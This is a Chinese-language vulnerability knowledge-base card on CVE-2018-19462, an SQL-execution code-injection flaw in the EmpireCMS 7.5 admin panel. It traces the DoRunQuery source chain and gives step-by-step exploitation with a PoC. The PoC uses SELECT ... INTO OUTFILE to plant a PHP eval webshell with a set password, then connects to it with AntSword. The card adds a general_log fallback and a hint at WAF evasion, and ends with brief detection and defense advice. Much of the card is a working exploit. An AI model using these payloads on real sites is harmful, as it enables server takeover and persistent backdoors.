---
id: web-php-rce-empirecms-admin-sql-exec-dorunquery-into-outfile
title: 帝国CMS 7.5 及之前后台执行 SQL 语句代码注入（CVE-2018-19462）：DoRunQuery 过滤不严，INTO OUTFILE 写 PHP 马
type: scenario
domain: web
path: web/php/rce
technique: empirecms-admin-sql-exec-dorunquery-into-outfile
tags:
- empirecms
- php
- cve-2018-19462
- code-injection
- sqli
- into-outfile
- webshell
- rce
cve:
- CVE-2018-19462
severity: high
confidence: high
affected_versions: EmpireCMS 7.5 及之前版本（CVE-2018-19462）
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V903
  verified_at: '2026-11-17T12:40:53+08:00'
  notes: '已对照原文+37图核对：文章明确写『EmpireCMS7.5及之前版本中的 admindbDoSql.php 存在代码注入漏洞』，affected_versions『EmpireCMS 7.5 及之前版本（CVE-2018-19462）』为原文明确表述，保留；ExecSql 从 {dbtbpre}enewssql 取 sqltext→RepSqlTbpre 仅替换 [!db.pre!]→DoRunQuery 按 ;\n 分段/按 \n 拆行/跳过 # 与 -- 注释后直接 query 的源码与原文一致；后台『备份与恢复数据→执行SQL语句』（图21/22）、OUTFILE 中一句话 Get.php 与『SQL语句执行完毕』（图26/27）、phpinfo 与 DOCUMENT_ROOT=C:/phpStudy/PHPTutorial/WWW（图24/25）、secure_file_priv 报错与 my.ini 置空（图30/31）均一致。dedup 无同链：EmpireBak 备份 tablename 注入为 phomebak.php 不同函数，empirecms-model-import-mod 为 CVE-2018-18086 另一入口；OUTFILE 通用卡为注入点进 SQL 而非后台 SQL 执行功能。其余 skipped（18086 模型导入、两处 javascript: 伪协议 XSS、环境搭建、secure_file_priv/general_log 变体）与既有卡对得上。PoC 未在本机复跑。'
url: /docs/web/php/rce/web-php-rce-empirecms-admin-sql-exec-dorunquery-into-outfile/
draft: false
kb_aliases:
- EmpireCMS 代码注入
- CVE-2018-19462
- admindbDoSql.php
- DoRunQuery
- 帝国CMS 后台执行SQL
- INTO OUTFILE 写马
---

## 一句话结论

帝国CMS 7.5 及之前版本的后台「备份与恢复数据 → 执行 SQL 语句」功能中，`/e/admin/db/DoSql.php` 的 `ExecSql` 从数据库取出 `sqltext` 后只经 `RepSqlTbpre` 做 `[!db.pre!]` 前缀替换，再交给 `DoRunQuery` 按行拆分直接 `$empire->query()` 执行，几乎不过滤 SQL 关键字；管理员（或拿到后台的攻击者）执行 `select '<?php @eval($_POST[xxx])?>' into outfile '<web路径>'` 即可写入 PHP webshell，前提是 MySQL `secure_file_priv` 允许写目录且已知网站绝对路径。

## 原理

- **入口**：后台「备份与恢复数据 → 执行 SQL 语句」/「增加 SQL 语句」把用户输入的 SQL 保存到 `phome_enewssql` 表；`ExecSql($id,...)` 按 id 取出 `sqltext`。
- **处理链**：
  - `RepSqlTbpre($sql)` 只做 `str_replace('[!db.pre!]',$dbtbpre,$sql)`，即仅替换表前缀，不校验/过滤 SQL 内容。
  - `DoRunQuery($sql)` 把 `\r` 归一为 `\n`，按 `";\n"` 分段、再按 `"\n"` 拆行，跳过以 `#` 或 `--` 开头的注释行，其余 `trim` 后直接 `$empire->query($query)` 执行。
- **代码注入/任意 SQL**：由于没有限制语句类型，攻击者可执行任意 MySQL 语句，包括 `SELECT ... INTO OUTFILE`、多语句等；后台管理员权限本身就是该功能的使用者，因此该漏洞的价值主要是"后台账号 → 直接 writeshell"，并可绕过常规 SQL 注入点的过滤。
- **写马条件**：`secure_file_priv` 为空（或包含目标目录）时 `INTO OUTFILE` 可写；文件路径需为 Web 根下的绝对路径（Windows 用 `C:/phpStudy/PHPTutorial/WWW/.../Get.php`），可通过先写一个 `phpinfo()`（同功能 `file_put_contents` 或 OUTFILE）读取 `DOCUMENT_ROOT`/`SCRIPT_FILENAME` 确认。
- **为什么算代码注入**：`sqltext` 被视为可信代码直接执行，且 `DoRunQuery` 的注释/分段逻辑可被构造语句利用（如把恶意语句拆成多行执行），本质是把数据当代码。
- **常见限制**：`secure_file_priv = NULL` 时 OUTFILE 报 `--secure-file-priv option so it cannot execute this statement`，需改用 general_log/慢查询日志写马或其它文件写入点；WAF 可能拦截明文一句话，需要编码器/加密马。

## 触发条件

- 目标为帝国CMS 7.5 及之前版本，攻击者拥有后台管理员会话（弱口令、源码泄露哈希破解等）。
- 后台「执行 SQL 语句」功能可用，数据库账号具备 `FILE` 权限且 `secure_file_priv` 允许写目标目录。
- 已知 Web 绝对路径（phpinfo、报错、已知部署路径）。
- 目标未拦截 `INTO OUTFILE` 或可用日志写文件替代。

## 利用步骤

1. 登录 `/e/admin/` 后台，进入「备份与恢复数据 → 执行 SQL 语句」。
2. 先用 `select '<?php phpinfo();?>' into outfile 'C:/phpStudy/PHPTutorial/WWW/EmpireCMS/e/admin/info.php'` 或同功能写文件确认可写，并访问页面读取 `DOCUMENT_ROOT`/`SCRIPT_FILENAME` 得到 Web 根绝对路径。
3. 执行 `select '<?php @eval($_POST[LEOGG])?>' into outfile 'C:/phpStudy/PHPTutorial/WWW/EmpireCMS/e/admin/Get.php'`。
4. 页面提示「SQL语句执行完毕」后访问 `/EmpireCMS/e/admin/Get.php`，用蚁剑/菜刀以密码 `LEOGG` 连接。
5. 若 `secure_file_priv` 为 NULL，改用 general_log（`set global general_log_file='...'; set global general_log=on; select '<?php ...?>'`）或其它文件写入点。

## PoC

```sql
select '<?php phpinfo();?>' into outfile 'C:/phpStudy/PHPTutorial/WWW/EmpireCMS/e/admin/info.php';
select '<?php @eval($_POST[LEOGG])?>' into outfile 'C:/phpStudy/PHPTutorial/WWW/EmpireCMS/e/admin/Get.php';
```

```text
# 后台提示
SQL语句执行完毕
# 访问
http://target/EmpireCMS/e/admin/Get.php
```

原文在帝国CMS 7.5 环境完成写马与蚁剑连接；PoC 未在本机复跑。

## 变体与关联

- **secure_file_priv 限制**：报错 `The MySQL server is running with the --secure-file-priv option...` 时，可改用 general_log/慢查询日志写马（见 [[web-generic-sqli-mysql-outfile-general-log-webshell]]、[[web-php-taocms-sql-exec-general-log-webshell]]）；本地可把 my.ini 的 `secure_file_priv=` 置空复现。
- **同产品模型导入**：帝国CMS 7.5 还有后台导入系统模型 `.mod` getshell（CVE-2018-18086），见 [[web-generic-file-upload-empirecms-model-import-mod-php-rce]]；两条链都只需后台管理员。
- **后台 SQL 执行功能滥用**：taocms 等 CMS 的 SQL 执行功能同类问题；本卡差异是 `DoRunQuery` 的分段/注释处理与 CVE 编号。
- 边界：无后台权限、`FILE` 权限被回收、`secure_file_priv` 限制且无日志写权限、Web 目录不可写时失败。

## 检测与防御

- 检测：后台执行含 `INTO OUTFILE`、`general_log`、`@@version` 等的 SQL；Web 目录新增 PHP 文件；`phome_enewssql` 中出现可疑 SQL 记录。
- 防御：升级帝国CMS；移除/限制后台 SQL 执行功能，仅允许只读查询并做白名单；数据库账号回收 `FILE` 权限、`secure_file_priv` 指向空目录；后台强口令与访问控制。
